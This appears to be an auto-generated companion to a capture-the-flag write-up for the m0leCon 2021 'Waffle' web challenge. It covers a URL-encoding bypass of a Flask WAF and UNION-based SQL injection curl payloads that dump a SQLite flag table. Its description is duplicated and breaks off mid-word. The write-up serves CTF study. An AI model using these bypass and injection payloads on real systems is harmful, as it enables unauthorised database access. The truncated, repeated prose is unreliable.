# Waffle

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E54F221B25C3948C`
> Repository: C4T-BuT-S4D/m0leCon-2021-writeups
> Original path: web/Waffle/readme.md
> Source: https://github.com/C4T-BuT-S4D/m0leCon-2021-writeups/blob/006d5729cbe09da71fe07346b7fcaa90d97010fd/web/Waffle/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Waffle In this challenge we were presented with a Golang HTTP server behind the Flask firewall. The goland server had 2 interesting endpoints, and so did the WAF: 1. /gettoken: this endpoint validated that the promocode get-parameter equals toi string FREEWAF, and thw WAF checks the contrary. To bypass the WAF, one can notice that Flask urldecodes the path, so we make the request to /gettoken%3f?promocode=FREEWAF, and the whole string will be considered as path, so the get-parameter check will not trigger. After that, Flask will make the request to appHost+path, where the path is already urlencoded, effectively passing the promocode as get-parameter. Final request for (1): 2. /search: this endpoint searches the database for waffles matching some criteria. There's a clear sql injection in all fields, but the WAF checks that all parameters are numbers or alphanumeric strings. However, afte

## Concept

Waffle In this challenge we were presented with a Golang HTTP server behind the Flask firewall. The goland server had 2 interesting endpoints, and so did the WAF: 1. /gettoken: this endpoint validated that the promocode get-parameter equals toi string FREEWAF, and thw WAF checks the contrary. To bypass the WAF, one can notice that Flask urldecodes the path, so we make the request to /gettoken%3f?promocode=FREEWAF, and the whole string will be considered as path, so the get-parameter check will not trigger. After that, Flask will make the request to appHost+path, where the path is already urlencoded, effectively passing the promocode as get-parameter. Final request for (1): 2. /search: this endpoint searches the database for waffles matching some criteria. There's a clear sql injection in all fields, but the WAF checks that all parameters are numbers or alphanumeric strings. However, afte

## Objective

Reproduce the documented solution for Waffle and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

curl, strings

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl -v --path-as-is "http://waffle.challs.m0lecon.it/gettoken%3fcreditcard=123&promocode=FREEWAF"
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl --path-as-is -XPOST --cookie "token=<REDACTED_SECRET>" --data "{\"name\": \"' or 1=1 union select 1, 1, 1, name from sqlite_master where type = 'table' -- \", \"name\": \"flag\"}" "http://waffle.challs.m0lecon.it/search"
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl --path-as-is -XPOST --cookie "token=<REDACTED_SECRET>" --data "{\"name\": \"' or 1=1 union select 1, 1, 1, * from flag -- \", \"name\": \"flag\"}" "http://waffle.challs.m0lecon.it/search"
```

## Source

- Repository: `C4T-BuT-S4D/m0leCon-2021-writeups`
- Path: `web/Waffle/readme.md`
- Commit: `006d5729cbe09da71fe07346b7fcaa90d97010fd`
- URL: https://github.com/C4T-BuT-S4D/m0leCon-2021-writeups/blob/006d5729cbe09da71fe07346b7fcaa90d97010fd/web/Waffle/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
